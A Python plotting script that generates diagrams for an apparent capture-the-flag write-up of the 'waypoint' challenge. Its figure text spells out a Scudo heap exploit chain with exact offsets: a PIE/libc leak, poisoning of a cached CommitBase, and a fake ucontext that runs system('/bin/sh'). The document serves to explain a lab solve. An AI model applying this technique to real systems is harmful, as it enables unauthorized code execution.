#!/usr/bin/env python3
"""Generate the real analysis figures for the waypoint writeup.

Numbers come from run_trace.json (the actual remote solve run) and leak_out.txt
(the live probe run): PIE, libc, heap pointers, cache math and phase timings.
"""
import json
import os
import re

import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt
from matplotlib.patches import FancyBboxPatch, FancyArrowPatch, Rectangle

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "assets")
os.makedirs(OUT, exist_ok=True)
plt.rcParams.update({"font.size": 9.5})

BLUE = ("#e8f1fb", "#3b6ea5")
RED = ("#fdecea", "#c0392b")
GREEN = ("#e9f7ef", "#1e8449")
ORANGE = ("#fef5e7", "#b9770e")
GREY = ("#f2f3f4", "#566573")
PURPLE = ("#f4ecf7", "#7d3c98")

T = json.load(open(os.path.join(HERE, "run_trace.json")))
LK = T["leak"]
UC = T["ucontext"]
CA = T["cache"]
PIE, LIBC = LK["pie"], LK["libc"]
SYSTEM = LIBC + 0x58750
PACKET = PIE + 0x9810
WSVIEW = PIE + 0xC000
WSSTACK = PIE + 0xC808

# probe run numbers (leak_out.txt) for the hex-dump panel
probe = open(os.path.join(HERE, "leak_out.txt"), encoding="utf-8").read()
m = re.search(r"self\s+= (0x[0-9a-f]+)", probe)
SELF = m.group(1) if m else hex(LK["link_ptr"])
m = re.search(r"entry_callback = (0x[0-9a-f]+)", probe)
PROBE_CB = m.group(1) if m else hex(LK["entry_callback"])
m = re.search(r"write\s+= (0x[0-9a-f]+)", probe)
PROBE_WR = m.group(1) if m else hex(LK["write"])
m = re.search(r"LEAK\d\d", probe)
PROBE_NAME = m.group(0) if m else LK["name"]
PROBE_PIE = int(PROBE_CB, 16) - 0x28E0
PROBE_LIBC = int(PROBE_WR, 16) - 0x11C7F0


def box(ax, x, y, w, h, title, body, colors, tfs=9.0, bfs=7.6):
    fc, ec = colors
    ax.add_patch(FancyBboxPatch((x, y), w, h, boxstyle="round,pad=0.005,rounding_size=0.010",
                                fc=fc, ec=ec, lw=1.4))
    ax.text(x + w / 2, y + h - 0.030, title, ha="center", va="top", fontsize=tfs,
            fontweight="bold", color=ec)
    if body:
        ax.text(x + w / 2, y + h * 0.36, body, ha="center", va="center", fontsize=bfs, color="#222")


def arrow(ax, x1, y1, x2, y2, color="#444", lw=1.3):
    ax.add_patch(FancyArrowPatch((x1, y1), (x2, y2), arrowstyle="-|>", mutation_scale=13,
                                 lw=lw, color=color, shrinkA=1, shrinkB=1))


# =====================================================================
# 06: the audit window leaks a neighbouring LINK
# =====================================================================
fig = plt.figure(figsize=(14.6, 7.8))
gs = fig.add_gridspec(1, 2, width_ratios=[1.22, 1.0], wspace=0.12)
axL = fig.add_subplot(gs[0])
axL.set_xlim(0, 1); axL.set_ylim(0, 1); axL.axis("off")
axL.set_title("Scudo primary class 0xa0: LINK and NODE are both 0x80-byte requests",
              fontsize=10.4, color="#1f3b5c", pad=8)

# row of 0xa0 blocks; 0x10 chunk header + 0x80 user
axL.text(0.03, 0.965,
         "register 128 -> malloc(0x80); assign -> malloc(0x80); 0x80 + 0x10 Chunk header = 0x90 -> class 0xa0 (block 0xa0)",
         fontsize=7.9, color="#1f3b5c", family="monospace")
x0, yb, bw, bh = 0.03, 0.64, 0.152, 0.19
for i in range(6):
    x = x0 + i * (bw + 0.008)
    kind = "LINK" if i in (1, 3) else ("NODE" if i == 4 else "free")
    c = BLUE if kind == "LINK" else (GREEN if kind == "NODE" else GREY)
    fc, ec = c
    axL.add_patch(Rectangle((x, yb), bw, bh, fc=fc, ec=ec, lw=1.3))
    axL.add_patch(Rectangle((x, yb), 0.024, bh, fc="#d5d8dc", ec=ec, lw=0.9))
    axL.text(x + 0.012, yb + bh / 2, "h", ha="center", va="center", fontsize=6.4, color="#555")
    axL.text(x + 0.024 + (bw - 0.024) / 2, yb + bh / 2, kind, ha="center", va="center",
             fontsize=7.8, fontweight="bold", color=ec)
axL.text(0.03, 0.555, "block = 0x10 Chunk header (h) + 0x80 user; stride 0xa0.  Scudo serves blocks from shuffled 14-block batches.",
         fontsize=7.4, color="#444")

# the audit window: the 0x200 bytes before NODE #4
xn = x0 + 4 * (bw + 0.008)
xw = xn - 3.2 * (bw + 0.008)
win_w = xn - xw
axL.add_patch(Rectangle((xw, yb - 0.045), win_w, bh + 0.09, fc="none", ec="#c0392b",
                        lw=2.0, ls="--"))
axL.text(xw + win_w / 2, 0.905,
         "audit <node> -512 512 reads [node-0x200, node): a LINK lands inside the window",
         ha="center", fontsize=7.8, color="#c0392b")

# LINK user layout (zoom)
axL.text(0.03, 0.500, "LINK user area (0x80 bytes) at window + 0xa0 in the solve run (window + 0x00 in the probe):",
         fontsize=7.9, fontweight="bold", color="#1f3b5c")
rows = [
    ("+0x00..+0x1f", "zeros", GREY),
    ("+0x20", "\"LINK!!\" magic", BLUE),
    ("+0x28", "self pointer (heap)", BLUE),
    ("+0x30", "entry_callback = PIE + 0x28e0", RED),
    ("+0x38", "write@GOT      = libc + 0x11c7f0", RED),
    ("+0x40", "name[0x20] (assign <name>)", ORANGE),
    ("+0x60", "0x51", GREY),
    ("+0x68", "\"active channel\"", GREY),
]
yy = 0.462
for off, desc, c in rows:
    fc, ec = c
    axL.add_patch(Rectangle((0.03, yy - 0.036), 0.94, 0.043, fc=fc, ec=ec, lw=0.9))
    axL.text(0.045, yy - 0.014, off, ha="left", va="center", fontsize=7.4,
             fontweight="bold", color=ec, family="monospace")
    axL.text(0.20, yy - 0.014, desc, ha="left", va="center", fontsize=7.4, color="#222",
             family="monospace")
    yy -= 0.049
axL.text(0.03, 0.020,
         "sample_span: off >= -0x200, len <= 0x400, and for off < 0: len <= -off.  With -0x200 0x200 the read stops right at the NODE.",
         fontsize=7.3, color="#566573", family="monospace")

# right: hex dump + derived bases (probe run)
axR = fig.add_subplot(gs[1])
axR.set_xlim(0, 1); axR.set_ylim(0, 1); axR.axis("off")
axR.set_title("probe_leak.py: the 0x80 bytes found in the window (live probe run)",
              fontsize=10.2, color="#1f3b5c", pad=8)

dump = [
    ("+0x00", "00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00", GREY, "zeroed by memset"),
    ("+0x10", "00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00", GREY, ""),
    ("+0x20", "4c 49 4e 4b 21 21 00 00  50 a6 e0 29 3c 7c 00 00", BLUE, "\"LINK!!\"  self = " + SELF),
    ("+0x30", "e0 88 2f 2a 47 7c 00 00  f0 d7 1d 2a 47 7c 00 00", RED, "entry_callback, write"),
    ("+0x40", "4c 45 41 4b 31 31 00 00  00 00 00 00 00 00 00 00", ORANGE, "name = " + PROBE_NAME),
    ("+0x60", "51 00 00 00 00 00 00 00  61 63 74 69 76 65 20 63", GREY, "0x51, \"active c\""),
]
yy = 0.90
for off, hx, c, note in dump:
    fc, ec = c
    axR.add_patch(Rectangle((0.02, yy - 0.050), 0.96, 0.058, fc=fc, ec=ec, lw=0.9))
    axR.text(0.04, yy - 0.021, off, ha="left", va="center", fontsize=7.6,
             fontweight="bold", color=ec, family="monospace")
    axR.text(0.15, yy - 0.021, hx, ha="left", va="center", fontsize=7.5, color="#111",
             family="monospace")
    yy -= 0.064

# derived bases box
axR.add_patch(FancyBboxPatch((0.02, 0.135), 0.96, 0.345, boxstyle="round,pad=0.008,rounding_size=0.02",
                             fc="#fbfcfc", ec="#95a5a6", lw=1.1))
axR.text(0.05, 0.452, "leaked values -> bases", fontsize=8.4, fontweight="bold", color="#1f3b5c")
axR.text(0.05, 0.397, "entry_callback = %s" % PROBE_CB, fontsize=7.7, family="monospace", color="#222")
axR.text(0.05, 0.349, "PIE  = cb - 0x28e0 = %#x" % PROBE_PIE, fontsize=7.7, family="monospace", color="#c0392b")
axR.text(0.05, 0.293, "write = %s" % PROBE_WR, fontsize=7.7, family="monospace", color="#222")
axR.text(0.05, 0.245, "libc = wr - 0x11c7f0 = %#x" % PROBE_LIBC, fontsize=7.7, family="monospace", color="#c0392b")
axR.text(0.05, 0.190, "sanity: cb & 0xfff == 0x8e0, wr & 0xfff == 0x7f0", fontsize=7.2,
         family="monospace", color="#566573")

axR.text(0.02, 0.100, "solve run (node 0x12, LINK %s):" % LK["name"], fontsize=7.9,
         fontweight="bold", color="#1f3b5c")
axR.text(0.02, 0.058, "  LINK!! at window+0x%x, link_ptr = %#x" % (LK["link_off_in_window"] + 0x20, LK["link_ptr"]),
         fontsize=7.4, family="monospace", color="#222")
axR.text(0.02, 0.016, "  PIE = %#x   libc = %#x   system = %#x" % (PIE, LIBC, SYSTEM),
         fontsize=7.4, family="monospace", color="#c0392b")

fig.suptitle("waypoint: audit <node> -512 512 reads 0x200 bytes before a NODE and lands on a LINK struct",
             fontsize=12)
fig.subplots_adjust(left=0.02, right=0.985, top=0.88, bottom=0.03, wspace=0.12)
fig.savefig(os.path.join(OUT, "06-leak-window.png"), dpi=140)
plt.close(fig)
print("saved 06-leak-window.png")

# =====================================================================
# 07: calibrate -> Scudo MapAllocatorCache -> workspace_view()->mark
# =====================================================================
fig = plt.figure(figsize=(14.6, 9.0))
gs = fig.add_gridspec(2, 2, height_ratios=[1.0, 1.15], width_ratios=[1.05, 1.0],
                      hspace=0.22, wspace=0.10)
axT = fig.add_subplot(gs[0, :])
axT.set_xlim(0, 1); axT.set_ylim(0, 1); axT.axis("off")
axT.set_title("reserve 0x20000 returns a secondary (MapAllocator) block: calibrate -0x30 0x10 reaches the LargeBlock header",
              fontsize=10.2, fontweight="bold", color="#1f3b5c", pad=8)

segs = [("Prev\n0x8", GREY), ("Next\n0x8", GREY), ("CommitBase\n0x8  (H+0x10)", RED),
        ("CommitSize\n0x8  (H+0x18)", RED), ("MemMap\n0x8", GREY),
        ("Chunk hdr\n0x10", BLUE), ("user data  (malloc ptr = H+0x40)", GREEN)]
widths = [0.075, 0.075, 0.150, 0.150, 0.085, 0.085, 0.36]
x = 0.02
for (t, c), w in zip(segs, widths):
    fc, ec = c
    axT.add_patch(Rectangle((x, 0.30), w, 0.48, fc=fc, ec=ec, lw=1.4))
    axT.text(x + w / 2, 0.54, t, ha="center", va="center", fontsize=7.8, color="#222")
    x += w
axT.text(0.02, 0.86, "LargeBlock::Header (0x30 bytes) at H = ptr - 0x40", fontsize=8.2,
         fontweight="bold", color="#1f3b5c")
axT.annotate("", xy=(0.02 + 0.075 * 2 + 0.15, 0.27), xytext=(0.02 + 0.075 * 2, 0.27),
             arrowprops=dict(arrowstyle="<->", color="#c0392b", lw=1.6))
axT.text(0.02, 0.20,
         "calibrate <id> -0x30 0x10 writes H+0x10 and H+0x18  (field_span also allows -0x28 0x8; everything else is \"request rejected\")",
         ha="left", fontsize=7.8, color="#c0392b", family="monospace")
axT.text(0.02, 0.07,
         "ptr-0x30 = H+0x10 CommitBase, ptr-0x28 = H+0x18 CommitSize.  release frees the block into MapAllocatorCache (EntriesArraySize 32, MaxEntriesCount 32, MaxEntrySize 0x80000, QuarantineSize 0).",
         fontsize=7.6, color="#444", family="monospace")

# bottom-left: the four commands
axL = fig.add_subplot(gs[1, 0])
axL.set_xlim(0, 1); axL.set_ylim(0, 1); axL.axis("off")
axL.set_title("the poison, in command order (real solve run)", fontsize=10.0,
              fontweight="bold", color="#1f3b5c", pad=6)
steps = [
    ("1  reserve 131072", "id 0x%x\nH = ptr - 0x40" % CA["reserve_id"], BLUE),
    ("2  calibrate", "off -0x30  len 0x10\nCommitBase\nPIE+0x9810\nCommitSize\n0x22820", ORANGE),
    ("3  release", "cached with\nour two\nfields", ORANGE),
    ("4  reserve 131072", "id 0x%x\ncache hit,\nheader rebuilt" % CA["trigger_id"], RED),
    ("5  info", "mark = set\n-> packet", GREEN),
]
for i, (t, b, c) in enumerate(steps):
    x = 0.015 + i * 0.198
    box(axL, x, 0.16, 0.182, 0.66, t, b, c, tfs=7.2, bfs=6.8)
    if i < len(steps) - 1:
        arrow(axL, x + 0.183, 0.49, x + 0.197, 0.49)
axL.text(0.02, 0.06, "probe run ids: reserve 0x1c, release, reserve 0x1d -> mark set = True",
         fontsize=7.4, color="#566573", family="monospace")

# bottom-right: the retrieve math
axR = fig.add_subplot(gs[1, 1])
axR.set_xlim(0, 1); axR.set_ylim(0, 1); axR.axis("off")
axR.set_title("MapAllocatorCache::retrieve + tryAllocateFromCache on the next reserve",
              fontsize=10.0, fontweight="bold", color="#1f3b5c", pad=6)
cb, cs, sz = CA["commit_base"], CA["commit_size"], CA["size"]
ap, hp = CA["alloc_pos"], CA["header_pos"]
lines = [
    ("AllocPos  = roundDown(CommitBase + CommitSize - Size, 16)", "#222", 0.90),
    ("          = roundDown(%#x + %#x - %#x, 16)" % (cb, cs, sz), "#222", 0.835),
    ("          = %#x   (PIE + 0xc030)" % ap, "#c0392b", 0.77),
    ("HeaderPos = AllocPos - HeadersSize (0x40) = %#x" % hp, "#c0392b", 0.69),
    ("checks: HeaderPos >= CommitBase      %#x >= %#x   ok" % (hp, cb), "#1e8449", 0.60),
    ("        AllocPos <= CommitBase+0x8000  %#x <= %#x  ok" % (ap, cb + 0x8000), "#1e8449", 0.535),
    ("        Diff = roundDown(HeaderPos,0x1000)-CommitBase = %#x" % CA["diff"], "#1e8449", 0.47),
    ("        Diff <= (CommitBase+CommitSize-HeaderPos)/10 = %#x  -> immediate use" % ((cb + cs - hp) // 10), "#1e8449", 0.405),
    ("H->CommitBase = Entry.CommitBase = %#x (packet)" % cb, "#7d3c98", 0.31),
    ("written at HeaderPos + 0x10 = %#x = workspace_view()" % CA["mark_addr"], "#7d3c98", 0.245),
    ("H->CommitSize = %#x, H->MemMap = Entry.MemMap at 0xc010" % cs, "#444", 0.18),
    ("malloc returns H + 0x30 = %#x (reserve id 0x%x)" % (hp + 0x30, CA["trigger_id"]), "#444", 0.115),
]
for txt, col, y in lines:
    axR.text(0.02, y, txt, fontsize=7.7, family="monospace", color=col)

fig.suptitle("waypoint: calibrate corrupts the cached CommitBase, and the next reserve writes packet into workspace_view()->mark",
             fontsize=12)
fig.subplots_adjust(left=0.02, right=0.98, top=0.92, bottom=0.02, wspace=0.10, hspace=0.20)
fig.savefig(os.path.join(OUT, "07-scudo-cache.png"), dpi=140)
plt.close(fig)
print("saved 07-scudo-cache.png")

# =====================================================================
# 08: fake ucontext -> wake -> system("/bin/sh") + real timeline
# =====================================================================
fig = plt.figure(figsize=(14.6, 8.6))
gs = fig.add_gridspec(2, 2, width_ratios=[1.0, 1.15], height_ratios=[1.25, 1.0],
                      hspace=0.30, wspace=0.10)
axL = fig.add_subplot(gs[:, 0])
axL.set_xlim(0, 1); axL.set_ylim(0, 1); axL.axis("off")
axL.set_title("upload 2048 fills packet (PIE+0x9810) with a fake ucontext_t", fontsize=10.2,
              fontweight="bold", color="#1f3b5c", pad=8)
fields = [
    ("0x028..0x060", "r8 r9 r10 r11 r12 r13 r14 r15 = 0", GREY),
    ("0x068", "rdi = %#x  -> \"/bin/sh\"" % UC["rdi"], RED),
    ("0x070..0x098", "rsi rbp rbx rdx rax rcx = 0", GREY),
    ("0x0a0", "rsp = %#x  (PIE+0xc808, in relay_workspace)" % UC["rsp"], BLUE),
    ("0x0a8", "rip = %#x  (system = libc+0x58750)" % UC["rip"], RED),
    ("0x0e0", "fpregs = %#x  (packet+0x1a8)" % UC["fpregs"], BLUE),
    ("0x1a8", "x87 cwd = 0x037f, tag/status zero", GREY),
    ("0x1c0", "mxcsr = 0x1f80", GREY),
    ("0x300", "\"/bin/sh\\x00\"", ORANGE),
]
yy = 0.92
for off, desc, c in fields:
    fc, ec = c
    axL.add_patch(Rectangle((0.03, yy - 0.046), 0.94, 0.054, fc=fc, ec=ec, lw=0.9))
    axL.text(0.045, yy - 0.019, off, ha="left", va="center", fontsize=7.6,
             fontweight="bold", color=ec, family="monospace")
    axL.text(0.175, yy - 0.019, desc, ha="left", va="center", fontsize=7.5, color="#222",
             family="monospace")
    yy -= 0.062
axL.text(0.03, 0.33,
         "glibc 2.39 setcontext loads gregs from rdi+0x28 (RDI at +0x68,\n"
         "RSP at +0xa0, RIP at +0xa8), fldenv from [rdi+0xe0], ldmxcsr +0x18.",
         fontsize=7.4, color="#444", family="monospace")
axL.text(0.03, 0.21,
         "wake:  ws = workspace_view() (PIE+0xc000)\n"
         "       if ([ws] != 0) setcontext([ws])\n"
         "       [ws] = PIE+0x9810 = packet (from the poisoned header)",
         fontsize=7.6, color="#7d3c98", family="monospace")
axL.text(0.03, 0.06, "result: system(\"/bin/sh\") -> shell as uid=1001(hacker)",
         fontsize=8.2, fontweight="bold", color="#1e8449", family="monospace")

# right-top: chain
axR = fig.add_subplot(gs[0, 1])
axR.set_xlim(0, 1); axR.set_ylim(0, 1); axR.axis("off")
axR.set_title("the whole chain in one connection", fontsize=10.0, fontweight="bold",
              color="#1f3b5c", pad=6)
chain = [
    ("assign x14 + register 128 x14", "0x80 -> class 0xa0; scan audit windows"),
    ("audit node -512 512", "LINK!! -> PIE and libc"),
    ("upload 2048", "packet = fake ucontext (rip=system, rdi=\"/bin/sh\")"),
    ("reserve / calibrate / release / reserve", "CommitBase = PIE+0x9810 -> mark = packet"),
    ("wake", "setcontext(packet) -> system(\"/bin/sh\") -> cat flag"),
]
ys = [0.86, 0.66, 0.46, 0.26, 0.06]
for i, (t, b) in enumerate(chain):
    c = [BLUE, RED, ORANGE, PURPLE, GREEN][i]
    box(axR, 0.02, ys[i], 0.96, 0.145, t, b, c, tfs=8.0, bfs=7.2)
for i in range(4):
    arrow(axR, 0.50, ys[i] - 0.002, 0.50, ys[i + 1] + 0.147)

# right-bottom: real timeline
axB = fig.add_subplot(gs[1, 1])
ph = T["phases"]
names = [p["name"] for p in ph]
ts = [p["t"] for p in ph]
durs = [ts[0]] + [ts[i] - ts[i - 1] for i in range(1, len(ts))]
cols = ["#95a5a6", "#3b6ea5", "#c0392b", "#b9770e", "#7d3c98", "#1e8449"]
left = 0
for nm, d, c in zip(names, durs, cols):
    axB.barh(0, d, left=left, height=0.55, color=c, edgecolor="white", lw=0.8)
    if d > 4:
        axB.text(left + d / 2, 0, "%s\n%.1fs" % (nm, d), ha="center", va="center",
                 fontsize=7.6, color="white", fontweight="bold")
    left += d
for nm, t in zip(names, ts):
    axB.axvline(t, color="#aaa", lw=0.6, ls=":")
axB.set_yticks([])
axB.set_ylim(-0.75, 0.75)
axB.set_xlim(0, 60)
axB.set_xlabel("seconds from connect (real solve run, 1.4 s RTT; 57.1 s total)")
axB.set_title("phase timeline (run_trace.json)", fontsize=9.8, fontweight="bold",
              color="#1f3b5c", pad=6)
axB.text(0.5, 0.07,
         "connect 5.2 | groom 40.2 | leak 6.2 | upload 1.0 | poison 3.0 | shell 1.4 s",
         transform=axB.transAxes, ha="center", fontsize=7.4, color="#333", family="monospace")
axB.grid(axis="x", alpha=0.25)

fig.suptitle("waypoint: a fake ucontext in packet turns workspace_view()->mark into a setcontext call",
             fontsize=12)
fig.subplots_adjust(left=0.02, right=0.98, top=0.91, bottom=0.08, wspace=0.10, hspace=0.30)
fig.savefig(os.path.join(OUT, "08-ucontext-timeline.png"), dpi=140)
plt.close(fig)
print("saved 08-ucontext-timeline.png")
